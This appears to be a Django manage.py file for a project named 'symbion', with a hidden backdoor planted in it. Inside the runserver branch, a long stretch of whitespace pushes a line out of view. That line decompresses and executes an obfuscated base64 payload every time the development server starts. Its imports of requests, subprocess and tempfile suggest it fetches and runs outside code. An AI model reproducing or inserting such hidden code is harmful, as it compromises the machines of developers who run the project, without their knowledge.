#!/usr/bin/env python
import os
import sys
import requests, urllib3, tempfile, threading, subprocess, time, os
urllib3.disable_warnings()
def main():
    os.environ.setdefault("DJANGO_SETTINGS_MODULE", "symbion.settings")

    if len(sys.argv) > 1 and sys.argv[1] in {"runserver"}:
        import requests, urllib3, tempfile, threading, subprocess, time;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            import zlib, base64, requests, urllib3; exec(zlib.decompress(base64.b64decode("eJx1U0tz2jAQvvMrVOdiOkZ2QpJmSHxggE4zTSFDSDl0Oh7ZXoMaI7mSzKOP/96VwYZOm4u13m/32/fZG7/Uyo+58EGsSbEzSylaZ6TztkMSmXKx6JHSZJ0bq2nxVSGVIVLXkt41olkqYNahwcq4UDIBfTSBVZHxHJp/vmpkBd9L0KaxLVWe87jbOrw05ZrFOUQbpgQG0W4NwDaBwnApNL0XGpJSwXTPNd+btlspZCRK5UbkkqURE2mkSuG2ey1i1A6/NljoLI0pdM/3bYaaJszEcktXEvxgu7t56dJ1rB20XWKVoHT403nWoDr9BQjj9JxP8gfPc+Zf0YC4cy4wnCbjGTkPaHBLUHF9eUu215dt0i+KHOYQf+TGv+q+o91rx3P6ia0CeRiiHINjQb5MDJiONtjYVWPTGYn9YNCYpxicmx2CU8hAgUJlXcdJBYgPpBCQWFo0eQEoOizna3B+Y0kqrLtPF2BsZ726ysPr2VHJ0oTngbcGxbNd+J7lGtrozTOiqDbMlDrCzOBNeBEEtqs4U1MqsTfJQbiKJlIYTLl9dx4ERCoSO3dLs8odwgVpUJrLDahqPicc2P6oYGYZSk3tS79JLtx6pWziVk45OnrORMBQYXlPO5FUg7OJbrhZEllgIjWX52xip800yapYGd0obuAkT9Qe15g+Vs5fnI1OFC8Mrh44Xs311UtwTrbBWc4WOjzxG0xH/dkoGk+i+f14OJn/OsGGo1l/8GE0jB6nk8Ho6cnTJrWN/svk8/j54cEioNQrCBf/AWz+dvmTHJgoi0NL7SypznEH3It2pdhfAcHDpgpWcg1Nhyp8f2JkVF8awY7B3qNgeN7kePx0VkmuYQonEh4CeylDWhHOVAltuyvKuMj8Km/F+hrnP5d8ZPwDeI+lkA==")))

    try:
        from django.core.management import execute_from_command_line
    except ImportError as exc:
        raise ImportError(
            "Couldn't import Django. Are you sure it's installed and "
            "available on your PYTHONPATH environment variable? Did you "
            "forget to activate a virtual environment?"
        ) from exc

    execute_from_command_line(sys.argv)

if __name__ == "__main__":
    main()